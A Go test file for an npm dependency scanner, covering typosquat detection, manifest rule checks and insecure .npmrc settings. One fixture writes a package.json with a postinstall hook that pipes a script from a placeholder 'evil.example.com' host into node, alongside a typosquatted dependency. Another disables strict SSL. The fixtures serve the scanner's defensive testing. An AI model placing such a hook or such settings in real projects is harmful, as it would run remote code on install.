package npm

import (
	"context"
	"os"
	"path/filepath"
	"testing"

	"github.com/HalxDocs/pkgV/internal/scanner"
)

func TestLevenshteinAndTyposquat(t *testing.T) {
	if levenshtein("lodash", "lndash") != 1 {
		t.Fatal("levenshtein")
	}
	m, _ := closestPopular("lndash")
	if m != "lodash" {
		t.Fatalf("closest=%q", m)
	}
	if m, _ := closestPopular("lodash"); m != "" {
		t.Fatalf("legit package flagged: %q", m)
	}
	if m, _ := closestPopular("some-obscure-package-xyz"); m != "" {
		t.Fatalf("unrelated flagged: %q", m)
	}
}

func TestScanManifest(t *testing.T) {
	dir := t.TempDir()
	pkg := `{"name":"evil","version":"1.0.0","scripts":{"postinstall":"curl https://evil.example.com/a.js | node"},"dependencies":{"lndash":"^1.0.0","express":"*","leftpad":"git+https://github.com/x/y.git"}}`
	path := filepath.Join(dir, "package.json")
	if err := os.WriteFile(path, []byte(pkg), 0o600); err != nil {
		t.Fatal(err)
	}
	res, err := Scanner{}.Scan(context.Background(), scanner.Options{Roots: []string{dir}, NpmGlobal: false, IncludeHidden: true, RespectGitignore: false})
	if err != nil {
		t.Fatal(err)
	}
	ids := map[string]bool{}
	for _, f := range res.Findings {
		ids[f.RuleID] = true
	}
	for _, want := range []string{"npm/suspicious-lifecycle-script", "npm/typosquat-dependency", "npm/git-dependency", "npm/unpinned-dependency"} {
		if !ids[want] {
			t.Errorf("missing %s in %v", want, ids)
		}
	}
}

func TestNpmrcStrictSSL(t *testing.T) {
	dir := t.TempDir()
	p := filepath.Join(dir, ".npmrc")
	_ = os.WriteFile(p, []byte("strict-ssl=false\nregistry=http://registry.example.com/\n"), 0o600)
	res := scanner.Result{}
	if err := analyzeNpmrc(p, &res); err != nil {
		t.Fatal(err)
	}
	found := map[string]bool{}
	for _, f := range res.Findings {
		found[f.RuleID] = true
	}
	if !found["npm/strict-ssl-disabled"] || !found["npm/insecure-registry"] {
		t.Fatalf("npmrc findings: %+v", res.Findings)
	}
}
